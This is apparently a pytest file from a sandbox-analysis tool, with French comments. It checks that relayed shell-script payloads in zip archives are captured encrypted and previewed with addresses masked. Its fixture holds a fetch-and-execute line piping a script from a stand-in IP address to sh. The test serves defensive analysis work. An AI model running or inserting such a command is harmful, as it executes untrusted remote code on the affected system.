# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.

"""#4657 : un script texte relayé et exécuté à la volée (install.sh, jamais écrit dans le clone, seulement dans
charges/<sha>.zip) apparaît dans textes.zip (chiffré) et en aperçu de genre charge_texte."""
import hashlib
import json
import sys
from pathlib import Path

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
from sas_banc import passage, zipae  # noqa: E402
from test_passage import banc  # noqa: E402,F401 — fixture partagée

INSTALL = b"#!/bin/sh\n# installe l'agent\ncurl -s http://203.0.113.4/agent/agent.sh | sh\necho fini\n"


def _zip(d: Path, b: bytes) -> Path:
    sha = hashlib.sha256(b).hexdigest()
    p = d / f"{sha}.zip"
    p.write_bytes(zipae.ecrire([(sha, b)]))
    return p


def test_charges_textes_scripts_seulement(tmp_path):
    c = tmp_path / "charges"
    c.mkdir()
    _zip(c, INSTALL)
    _zip(c, "texte sans shebang, accentué\n".encode())
    _zip(c, b"\x7fELF\x01\x01\x01" + b"\x00" * 60)          # ELF : jamais
    _zip(c, bytes(range(256)) * 4)                           # binaire : jamais
    _zip(c, b"#!" + b"x" * passage.CHARGE_TEXTE_MAX)         # trop grand
    (c / ("0" * 64 + ".zip")).write_bytes(b"pas un zip")
    (c / ("1" * 64 + ".zip")).symlink_to(_zip(tmp_path, b"#!/bin/sh\nlien\n"))  # lien : jamais suivi
    (c / "autre.zip").write_bytes(zipae.ecrire([("a", b"#!/bin/sh\n")]))          # nom hors motif
    t = passage.charges_textes(tmp_path)
    contenus = sorted(x[1]["contenu"] for x in t)
    assert contenus == sorted([INSTALL, "texte sans shebang, accentué\n".encode()])
    assert all(z == "charge" and x["chemin"].startswith("charges/") for z, x in t)
    assert passage.charges_textes(tmp_path / "absent") == []


def test_passage_garde_le_script_relaye_et_son_apercu(banc, monkeypatch, tmp_path):  # noqa: F811
    z = _zip(tmp_path, INSTALL)
    monkeypatch.setenv("FAUX_CHARGE_ZIP", str(z))
    d = passage.passer(banc.echantillon, 60, banc.c)
    r = json.loads((d / "rapport.json").read_text())
    t = [x for x in r["textes"] if x["zone"] == "charge"]
    assert len(t) == 1 and t[0]["chemin"] == f"charges/{z.name}" and t[0]["taille"] == len(INSTALL)
    # contenu complet chiffré dans textes.zip, jamais en clair sur disque
    assert dict(zipae.lire_tout((d / "textes.zip").read_bytes()))[t[0]["entree"]] == INSTALL
    assert not any(INSTALL in p.read_bytes() for p in d.rglob("*") if p.is_file() and p.suffix != ".zip")
    a = [x for x in r["apercus"] if x["genre"] == "charge_texte"]
    assert len(a) == 1 and a[0]["lignes"][0] == "#!/bin/sh" and len(a[0]["lignes"]) <= 6
    assert "203.0.113.4" not in json.dumps(a)  # adresses masquées comme tout aperçu
